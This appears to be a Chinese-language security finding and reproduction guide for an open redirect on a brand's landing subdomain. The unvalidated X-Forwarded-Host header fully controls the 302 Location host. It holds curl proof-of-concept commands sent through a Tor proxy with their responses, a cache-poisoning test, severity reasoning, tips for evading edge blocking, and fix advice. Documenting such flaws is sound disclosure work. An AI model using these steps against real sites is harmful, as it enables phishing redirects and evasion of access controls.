# landing 子域 PHP 栈 X-Forwarded-Host 未校验 → 302 Location host 整段可控（开放跳转）

## 一、一句话本质

独立 PHP 落地页子域（`landing.<brand>.com`）在 `/login`、`/admin` 等路径返回 302，跳转目标由服务端用 **客户端可控且零校验的 `X-Forwarded-Host`（XFH）** 拼成 `https://<XFH>//join?cb=<原样>`。XFH 的 scheme+host 段被逐字采用，无域名白名单、无格式校验；而同一个真 `Host` 头走边缘 vhost 白名单会被直接拒（`deny code 60` / 连接 reset），证明 XFH 是一条**独立于 Host 校验之外的信任路径**。

## 二、适用条件 / 前置

1. 目标是**独立 PHP 栈的落地页子域**（本例 `landing.<brand>.com`），响应 `Server: PWS/8.3.1.0.8`，不要与主站 Next.js 栈的 XFH 条目混为一谈（那条注入点是 canonical/og:url 与 m. 前缀 307）。
2. **零账号 / 零 Cookie / 零凭据**，全部匿名只读 GET。
3. 需要一个能到达应用层的信道：本例为 Tor `--socks5-hostname 127.0.0.1:19071`（出口 216.239.90.19，与响应头 `X-Request-Ip` 一致）。直连若被边缘拒绝，先换出口/换信道，别当目标不可达。
4. 串行 ≥2.8s、每条请求带唯一 `cb=` 破缓存、UA 用桌面 Chrome。
5. **危害成立还需要一个原样透传 XFH 的中间层**（企业代理、共享网关、第三方反代、链接预览/截图 bot、部分 CDN 回源配置）。浏览器无法自发设置该头 —— 报告里必须写明，不能表述成「点链接必中」。
6. 验证一律用 `.example` 保留域，绝不指向真实第三方。

## 三、步骤 0：基线（唯一变量对照，必做）

```bash
H='https://landing.<brand>.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PX='--socks5-hostname 127.0.0.1:19071'     # 换成你这条能到应用层的信道；直连可用 --noproxy '*'

curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  "$H/login?cb=qa$(date +%s)1" | grep -iE '^(HTTP|location|server|content-length)'
```

期望回显：

```text
HTTP/1.1 302 Found
Content-Length: 0
location: https://<brand>.com//join?cb=qa...
Server: PWS/8.3.1.0.8
```

记下这个 Location 的 host（固定域）作为基线。

## 四、步骤 1：XFH 整段替换 Location 的 host（决定性判据 1）

```bash
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  -H 'X-Forwarded-Host: qaverify1.example' "$H/login?cb=qa$(date +%s)2" \
  | grep -iE '^(HTTP|location|server)'
```

```text
HTTP/1.1 302 Found
Content-Length: 0
location: https://qaverify1.example//join?cb=qa...
Server: PWS/8.3.1.0.8
```

**唯一变量只有 XFH，Location 的 host 段逐字等于注入值**；`//join` 与 `cb` 原样保留。

## 五、步骤 2：多值 × 多路径复现（排除单点/单值偶然，决定性判据 2）

```bash
# 第二个值，同一路径
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  -H 'X-Forwarded-Host: qaverify2.example' "$H/login?cb=qa$(date +%s)3" | grep -i '^location'

# 第三个值，换 /admin 路径
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  -H 'X-Forwarded-Host: qaverify3.example' "$H/admin?cb=qa$(date +%s)4" | grep -i '^location'
```

期望：

```text
location: https://qaverify2.example//join?cb=qa...
location: https://qaverify3.example//join?cb=qa...
```

判据：**≥3 个不同 XFH 值 × ≥2 个不同路径，Location 的 host 段 100% 逐字跟随** → 无域白名单、无格式校验，开放跳转成立。

## 六、步骤 3：证明这是 XFH 特有缺陷（真 Host 被边缘拦，关键区分）

```bash
# A) 真 Host 头 → 期望被拒
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  -H 'Host: qaverifyhost.example' "$H/robots.txt?cb=qa$(date +%s)5"

# B) 同一路径只加 XFH → 期望正常 200
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - \
  -H 'X-Forwarded-Host: qaverifyctl.example' "$H/robots.txt?cb=qa$(date +%s)6"
```

实测回显：

```text
# A
curl: (56) OpenSSL SSL_read: ... unexpected eof while reading     ← 连接被 reset
（另一轮）HTTP/1.1 403 Forbidden / Content-Length: 35 / Server: Byte-nginx
          via: cache06.oversea-US-IAD1 / x-exception-info: deny code 60
# B
HTTP/1.1 200 OK / Content-Type: text/plain / Server: PWS/8.3.1.0.8
User-agent: *
Allow: /
```

⇒ 真 Host 走 CDN vhost 白名单被拦死，**只有 XFH 这条取值路径直达源站且零校验**。这一条必须带上，否则无法排除「只是头部回显」的解释。

## 七、步骤 4：缓存投毒对照（本目标阴性，决定定级上限）

```bash
CB="qa$(date +%s)cache"
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  -H 'X-Forwarded-Host: qaverifycache.example' "$H/login?cb=$CB" | grep -iE '^(HTTP|location|X-Bdcdn-Cache-Status)'
sleep 3
curl -sS -k $PX --http1.1 --compressed -A "$UA" -D - -o /dev/null \
  "$H/login?cb=$CB" | grep -iE '^(HTTP|location|X-Bdcdn-Cache-Status)'
```

```text
毒化 ：302 / location: https://qaverifycache.example//join?cb=... / X-Bdcdn-Cache-Status: TCP_MISS,TCP_MISS
重读 ：302 / location: https://<brand>.com//join?cb=...          / X-Bdcdn-Cache-Status: TCP_MISS,TCP_MISS
```

⇒ 边缘未落共享缓存，注入不扩散到无头请求。**若匿名重读仍见注入域，则缓存投毒成立，应升 high。**

## 八、输入侧边界（同批实测，避免夸大）

| XFH 输入形态 | 响应 | 结论 |
|---|---|---|
| `www.<brand>.com@qaverifyui.example`（userinfo 形态） | `400 / 0B / Byte-nginx` | 不能做凭据混淆 |
| `qaverifyph.example/qaseg`（带路径段） | `400 / 0B / Byte-nginx` | 不能做路径穿越 |
| 正常域名（含 `.`） | 302，Location host 整段替换 | 只能整段换 host |
| 带 `<` `>` 等 HTML 元字符 | 边缘 400 | 无 HTML 上下文逃逸 |

## 九、旁证：同类 XFH 信任在 CDR 别名子域也存在（值被轻度改写，不单独计影响）

另一 CDR 跳转子域（`<cdr>.<brand>.com`）同样读该头：`X-Forwarded-Host: <brand>` → 301 正常分支；注入外部域 → 307 但值被边缘插入/改写字符（如 `zzunq9876.example` → `zzuad9876.example`），不可直接利用。**本条只记机理族，不单独计影响。**

## 十、判据表

| 观测 | 结论 |
|---|---|
| 不带 XFH → Location host = 固定真域 | 基线正确 |
| 加 XFH → Location host 逐字等于注入值（≥3 值 × ≥2 路径） | 开放跳转成立（medium） |
| 换 XFH 值但 Location host 不变 | 目标不由该头决定，不成立 |
| 真 Host 头也 200 且同样改写 | 非 XFH 特有缺陷（本例实测拒绝，排除） |
| 匿名重读毒化 URL 仍见注入域 | 缓存投毒成立，升 high |
| XFH 的 userinfo / path 形态也被接受 | 可利用面更大（本例实测 400 拒绝） |

## 十一、定级口径与影响

- **medium**：缺陷本体确定性可复现（3 值 × 2 路径，Location 的 scheme+host 完全由请求头决定），且该头**绕过了真 Host 的 vhost 白名单校验**，属独立的信任路径。可构造 `https://landing.<brand>.com/login?...` 的**真实主站域链接**，在透传 XFH 的中间层存在时把受害者导向验证者域 —— 可信域首跳钓鱼。
- **未升 high**：浏览器无法自发设置 XFH，触发依赖透传该头的中间层；且落地页仅 35B 纯文本、无登录表单，不能直接盗凭据；本轮未取得「受害者掉到验证者域后被接管」的闭环。
- **不属于**：query 参数型开放跳转（`?errorUrl=` / `?next=`），也不同主机、不同技术栈 —— 不要与同品牌其它开放跳转条目合并。

## 十二、与同品牌其它 XFH 条目的边界（不得合并）

| 维度 | 本条 | promotions 子域 PHP 条目 | 主站 Next.js 条目 |
|---|---|---|---|
| 主机 | `landing.<brand>.com` | `promotions.<brand>.com` | `www.<brand>.com` |
| 注入点 | 仅 302 `Location`（/login、/admin） | 29 处 script/link 资源 URL + /Promotion/ 302 | canonical/og:url/JSON-LD/Cookie Domain；m. 前缀 307 |
| 危害落点 | 钓鱼首跳 | 同源执行验证者域 JS | 搜索引擎/分享卡片污染、Cookie Domain 污染 |
| 资产与影响面 | 独立站点、无资源引用面 | 独立 PHP 栈 | Next.js SSR |

## 十三、修复建议

- 302 目标一律取**配置里的固定站点根**或**显式域名白名单**，不使用 `X-Forwarded-Host` 生成任何 URL。
- 若必须支持多域，在反代层**剥离客户端自带的 `X-Forwarded-Host`**，只允许可信层注入，并按白名单映射；未命中即回落默认站点根。
- 跳转目标改为相对路径（`/join?cb=...`），从根上消除绝对 URL 拼接。

## 十四、失败时的常见原因

- **全站 301 → 另一个品牌域 / 受限页**：出口地区被 CDN 地理分流，换出口/换信道。
- **只有 200 反射、没有 302**：XFH 没被透传（中间代理剥离该头），换裸 TCP / 原样透传的代理。
- **改 Host 就被 reset 或 403 deny code**：这是**预期行为**（vhost 白名单），不是失败；改 Host 从来不是本条的利用路径。
- **带 `<` `>` 或 `/` 的 XFH 得 400**：边缘 WAF 拦截，属阴性，不要反复重试。
- **两次请求 Location 域相同且都是真域**：可能命中了缓存副本 → 每条请求加唯一 `cb=`；也可能确实不消费该头（换路径再确认）。